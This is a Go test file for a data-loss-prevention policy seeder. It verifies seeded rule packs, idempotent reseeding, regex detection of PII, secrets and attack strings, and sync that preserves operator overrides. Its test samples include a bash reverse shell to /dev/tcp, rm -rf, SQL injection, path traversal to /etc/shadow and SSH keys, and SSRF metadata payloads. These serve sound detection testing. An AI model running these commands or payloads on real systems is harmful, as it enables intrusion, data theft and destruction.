package policy

import (
	"context"
	"regexp"
	"testing"
)

func TestSeeder(t *testing.T) {
	store := setupTestStore(t)
	ctx := context.Background()

	// 1. Initial Seed
	if err := Seed(ctx, store); err != nil {
		t.Fatalf("Seed failed: %v", err)
	}

	// Verify all 10 packs exist
	packs, err := store.ListPacks(ctx)
	if err != nil {
		t.Fatalf("ListPacks failed: %v", err)
	}
	const expectedPackCount = 10
	if len(packs) != expectedPackCount {
		t.Fatalf("expected %d seeded packs, got %d", expectedPackCount, len(packs))
	}

	expectedPackIDs := map[string]bool{
		"pack:tr-kvkk":           false,
		"pack:qa-qcb":            false,
		"pack:eu-gdpr":           false,
		"pack:us-privacy":        false,
		"pack:cloud-infra":       false,
		"pack:saas-tokens":       false,
		"pack:db-sanitization":   false,
		"pack:command-injection": false,
		"pack:path-traversal":    false,
		"pack:ssrf-defense":      false,
	}
	for _, p := range packs {
		if _, ok := expectedPackIDs[p.ID]; ok {
			expectedPackIDs[p.ID] = true
		}
	}
	for id, found := range expectedPackIDs {
		if !found {
			t.Errorf("pack %s was not found in seeded packs", id)
		}
	}

	// 2. Verify Idempotence: Second and third Seed calls must succeed without duplicates
	if err := Seed(ctx, store); err != nil {
		t.Fatalf("second Seed call failed: %v", err)
	}
	if err := Seed(ctx, store); err != nil {
		t.Fatalf("third Seed call failed: %v", err)
	}

	packsAfterReSeed, err := store.ListPacks(ctx)
	if err != nil {
		t.Fatalf("ListPacks after re-seed failed: %v", err)
	}
	if len(packsAfterReSeed) != expectedPackCount {
		t.Fatalf("expected %d packs after re-seed, got %d", expectedPackCount, len(packsAfterReSeed))
	}

	// 3. Verify all rule patterns compile, have CWE & Severity, and match intended payloads
	allRules, err := store.ListRules(ctx, "")
	if err != nil {
		t.Fatalf("ListRules failed: %v", err)
	}
	if len(allRules) < 40 {
		t.Fatalf("expected at least 40 seeded rules, got %d", len(allRules))
	}

	ruleMap := make(map[string]DlpPatternRule, len(allRules))
	for _, r := range allRules {
		ruleMap[r.ID] = r
		// Compile check
		if _, err := regexp.Compile(r.Regex); err != nil {
			t.Errorf("regex for rule %s failed to compile: %v", r.ID, err)
		}
		// CWE & Severity integrity check
		if r.CWE == "" {
			t.Errorf("rule %s has empty CWE", r.ID)
		}
		if r.Severity == "" {
			t.Errorf("rule %s has empty Severity", r.ID)
		}
	}

	// 4. Pattern matching table-driven tests
	matchTests := []struct {
		name        string
		ruleID      string
		sample      string
		shouldMatch bool
	}{
		// Turkey KVKK
		{"TCKN valid", "rule:tr-tckn", "Kullanıcının kimlik numarası 10000000146 olarak belirlendi", true},
		{"TCKN starts with 0", "rule:tr-tckn", "02345678901", false},
		{"TCKN short", "rule:tr-tckn", "12345", false},
		{"Turkey IBAN spaced lowercase", "rule:tr-iban", "tr33 0006 1005 1978 6457 8413 26", true},
		{"Turkey Phone valid intl", "rule:tr-phone", "+905321234567", true},
		{"Turkey Phone valid dash", "rule:tr-phone", "0555-123-45-67", true},

		// Qatar QCB
		{"Qatar QID valid", "rule:qa-qid", "Customer QID: 28412345678", true},
		{"Qatar QID invalid start", "rule:qa-qid", "18412345678", false},

		// EU GDPR
		{"EU Email valid", "rule:eu-email", "Contact us at support@example.com for help", true},
		{"EU Email invalid", "rule:eu-email", "not-an-email", false},
		{"EU Phone quoted", "rule:eu-phone", `{"phone": "+49 15112345678"}`, true},
		{"EU Card hyphenated", "rule:eu-credit-card", "4532-0151-1283-0366", true},
		{"EU IBAN Spain compact", "rule:eu-iban", "ES6210169658680581573550", true},
		{"EU IBAN UK compact", "rule:eu-iban", "GB94LWIQ85682035558566", true},
		{"EU IBAN Germany spaced in sentence", "rule:eu-iban", "Transfer to DE89 3704 0044 0532 0130 00 by Friday", true},
		{"EU IBAN Spain spaced in sentence", "rule:eu-iban", "ES91 2100 0418 4502 0005 1332 for rent", true},
		{"EU IBAN rejects lowercase prefix", "rule:eu-iban", "no12 3456 7890 123", false},
		{"EU IBAN does not shadow TR", "rule:eu-iban", "TR33 0006 1005 1978 6457 8413 26", false},
		{"EU IBAN does not shadow QA", "rule:eu-iban", "QA58DOHB00001234567890ABCDEFG", false},

		// Cloud Secrets
		{"AWS Access Key valid", "rule:cloud-aws-key", "AKIAIOSFODNN7EXAMPLE", true},
		{"AWS Access Key invalid", "rule:cloud-aws-key", "INVALID_PREFIX_0000", false},
		{"Cloud JWT valid", "rule:cloud-jwt", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.doNotLeakThisSignature123", true},
		{"PKCS#8 Private Key", "rule:cloud-private-key", "-----BEGIN PRIVATE KEY-----", true},
		{"Encrypted Private Key", "rule:cloud-private-key", "-----BEGIN ENCRYPTED PRIVATE KEY-----", true},

		// DB Sanitization
		{"DB Conn URI valid", "rule:db-conn-string", "postgres://admin:SuperSecretPass123!@db.internal:5432/production", true},
		{"DB Conn URI mongodb+srv", "rule:db-conn-string", "mongodb+srv://user:secret@cluster.example.net/db", true},
		{"DB Conn URI jdbc", "rule:db-conn-string", "jdbc:postgresql://user:secret@db.internal:5432/app", true},
		{"SQLi Tautology valid", "rule:db-sql-tautology", "' OR 1=1 --", true},
		{"SQLi Union valid", "rule:db-sql-union", "SELECT id FROM users UNION SELECT password FROM admins", true},
		{"SQLi Stacked valid", "rule:db-sql-stacked", "; DROP TABLE users", true},
		{"SQLi Comment multiline", "rule:db-sql-comment", "SELECT 1 --\nFROM users", true},
		{"SQLi Blind Delay valid", "rule:db-sql-blind-delay", "SELECT * FROM users WHERE id = 1 AND SLEEP(5)", true},
		{"SQLi Dump Query valid", "rule:db-dump-query", "SELECT table_name FROM information_schema.tables", true},

		// Command Injection (FAB)
		{"Cmd Chaining Pipe cat", "rule:cmd-chaining-pipe", "; cat /etc/passwd", true},
		{"Cmd Chaining Pipe rm", "rule:cmd-chaining-pipe", "&& rm -rf /tmp/data", true},
		{"Cmd Substitution $(...)", "rule:cmd-substitution", "echo $(whoami)", true},
		{"Cmd Substitution `...`", "rule:cmd-substitution", "echo `whoami`", true},
		{"Cmd Reverse Shell", "rule:cmd-reverse-shell", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", true},
		{"Cmd Destructive rm", "rule:cmd-destructive-rm", "rm -rf /var/log/*", true},

		// Path Traversal (FAB)
		{"Path Dot Dot", "rule:path-dot-dot", "../../../../etc/shadow", true},
		{"Path Encoded valid", "rule:path-encoded", "..%2f..%2f..%2fetc%2fpasswd", true},
		{"Path Encoded char-class bug fixed", "rule:path-encoded", "%2e%2efoo", false},
		{"Path Encoded %2e%2e%2f", "rule:path-encoded", "%2e%2e%2fetc%2fpasswd", true},
		{"Path Sensitive Unix", "rule:path-sensitive-unix", "/etc/passwd", true},
		{"Path Sensitive Unix macOS ssh", "rule:path-sensitive-unix", "/Users/alice/.ssh/id_ed25519", true},
		{"Path Sensitive Unix Linux ssh", "rule:path-sensitive-unix", "/home/alice/.ssh/config", true},
		{"Path Windows System", "rule:path-windows-system", "C:\\Windows\\System32\\cmd.exe", true},

		// SSRF Defense (FAB)
		{"SSRF AWS IMDS", "rule:ssrf-cloud-metadata", "http://169.254.169.254/latest/meta-data/", true},
		{"SSRF Loopback", "rule:ssrf-loopback-private", "http://127.0.0.1:8080/internal/admin", true},
		{"SSRF IPv6 Loopback", "rule:ssrf-loopback-private", "http://[::1]:8080/admin", true},
		{"SSRF Scheme gopher", "rule:ssrf-dangerous-schemes", "gopher://127.0.0.1:6379/_flushall", true},

		// SaaS Tokens (FAB + ADR-0075)
		{"Token OpenAI", "rule:token-openai", "sk-proj-abc123456789012345678901234567890123456789012345", true},
		{"Token OpenAI ignores kebab-case", "rule:token-openai", "task-management-service-handler-endpoint", false},
		{"Token OpenAI excludes Anthropic", "rule:token-openai", "sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789", false},
		{"Token Anthropic", "rule:token-anthropic", "sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789", true},
		{"Token GitHub PAT", "rule:token-github-pat", "ghp_123456789012345678901234567890123456", true},
		{"Token GitHub Extended", "rule:token-github-extended", "ghs_123456789012345678901234567890123456", true},
		{"Token HuggingFace", "rule:token-huggingface", "hf_1234567890123456789012345678901234", true},
		{"Token GitLab", "rule:token-gitlab", "glpat-12345678901234567890", true},
		{"Token npm", "rule:token-npm", "npm_123456789012345678901234567890123456", true},
		{"Token Stripe", "rule:token-stripe", "sk_live_123456789012345678901234", true},
		{"Token Stripe Restricted", "rule:token-stripe-extended", "rk_live_123456789012345678901234", true},
		{"Token Slack Webhook", "rule:token-slack-webhook", "https://hooks.slack.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX", true},
		{"Token SendGrid", "rule:token-sendgrid", "SG.abcdefghijklmnopqrstuv.abcdefghijklmnopqrstuvwxyz0123456789ABCDEFG", true},
		{"Token Vault", "rule:token-vault", "hvs.12345678901234567890123456", true},

		// US Privacy (FAB)
		{"US SSN valid", "rule:us-ssn", "SSN: 123-45-6789", true},
		{"US SSN invalid short", "rule:us-ssn", "SSN: 12-45-6789", false},
		{"US SSN invalid letters", "rule:us-ssn", "SSN: 12A-45-6789", false},
	}

	if got := ruleMap["rule:cmd-substitution"].Validator; got != "shell_cmd_substitution" {
		t.Fatalf("expected rule:cmd-substitution validator shell_cmd_substitution, got %q", got)
	}
	if got := ruleMap["rule:eu-iban"].Validator; got != "iban_mod97" {
		t.Fatalf("expected rule:eu-iban validator iban_mod97, got %q", got)
	}

	for _, tt := range matchTests {
		t.Run(tt.name, func(t *testing.T) {
			r, exists := ruleMap[tt.ruleID]
			if !exists {
				t.Fatalf("rule %s not found in store", tt.ruleID)
			}
			re := regexp.MustCompile(r.Regex)
			matched := re.MatchString(tt.sample)
			if matched != tt.shouldMatch {
				t.Errorf("rule %s MatchString(%q) = %v; want %v", tt.ruleID, tt.sample, matched, tt.shouldMatch)
			}
		})
	}
}

func TestSyncBuiltinRules_PreservesOperatorOverrides(t *testing.T) {
	store := setupTestStore(t)
	ctx := context.Background()

	if err := Seed(ctx, store); err != nil {
		t.Fatalf("initial Seed failed: %v", err)
	}

	// Simulate an operator profile override on a built-in rule.
	agentCfg := &AgentPolicyConfig{
		AgentName: "ops-agent",
		PackIDs:   []string{"pack:path-traversal", "pack:saas-tokens"},
		Overrides: []RuleOverride{
			{RuleID: "rule:path-encoded", Action: ActionBlock, Enabled: true},
		},
		CustomPatterns: []CustomPattern{
			{Name: "Corp Token", Regex: `CORP-[0-9]{8}`, Action: ActionBlock, Direction: DirectionBoth},
		},
		ToolExemptions: map[string]ToolExemption{
			"safe_reader": {Request: false, Response: true},
		},
	}
	if err := store.SaveAgentConfig(ctx, agentCfg); err != nil {
		t.Fatalf("SaveAgentConfig failed: %v", err)
	}

	// Simulate stale built-in rule regex from an older release.
	stale := &DlpPatternRule{
		ID:            "rule:path-encoded",
		Name:          "Encoded Path Traversal Sequences",
		Description:   "old",
		Category:      "security",
		Regex:         `(?i)%2e%2e[%2f%5c]`,
		DefaultAction: ActionAudit,
		Direction:     DirectionRequest,
		CWE:           "CWE-22",
		Severity:      "HIGH",
		IsBuiltin:     true,
	}
	if err := store.UpdateBuiltinRule(ctx, stale); err != nil {
		t.Fatalf("UpdateBuiltinRule stale failed: %v", err)
	}

	// First sync reconciles the stale rule and reports pack:path-traversal as changed.
	changed, err := SyncBuiltinRules(ctx, store)
	if err != nil {
		t.Fatalf("SyncBuiltinRules failed: %v", err)
	}
	foundPack := false
	for _, p := range changed {
		if p == "pack:path-traversal" {
			foundPack = true
		}
	}
	if !foundPack {
		t.Fatalf("expected pack:path-traversal in changed packs, got %v", changed)
	}

	gotRule, err := store.GetRule(ctx, "rule:path-encoded")
	if err != nil {
		t.Fatalf("GetRule failed: %v", err)
	}
	if gotRule.Regex == stale.Regex {
		t.Fatalf("expected built-in rule regex to be synced, still %q", gotRule.Regex)
	}

	// Second sync must be a strict no-op.
	changed2, err := SyncBuiltinRules(ctx, store)
	if err != nil {
		t.Fatalf("second SyncBuiltinRules failed: %v", err)
	}
	if len(changed2) != 0 {
		t.Fatalf("expected zero changed packs on second sync, got %v", changed2)
	}

	// Operator overrides, custom patterns, and tool exemptions must remain intact.
	gotCfg, err := store.GetAgentConfig(ctx, "ops-agent")
	if err != nil {
		t.Fatalf("GetAgentConfig failed: %v", err)
	}
	if len(gotCfg.Overrides) != 1 || gotCfg.Overrides[0].RuleID != "rule:path-encoded" || gotCfg.Overrides[0].Action != ActionBlock {
		t.Fatalf("operator override was altered: %+v", gotCfg.Overrides)
	}
	if len(gotCfg.CustomPatterns) != 1 || gotCfg.CustomPatterns[0].Name != "Corp Token" {
		t.Fatalf("operator custom pattern was altered: %+v", gotCfg.CustomPatterns)
	}
	if !gotCfg.ToolExemptions["safe_reader"].Response {
		t.Fatalf("operator tool exemption was altered: %+v", gotCfg.ToolExemptions)
	}
}
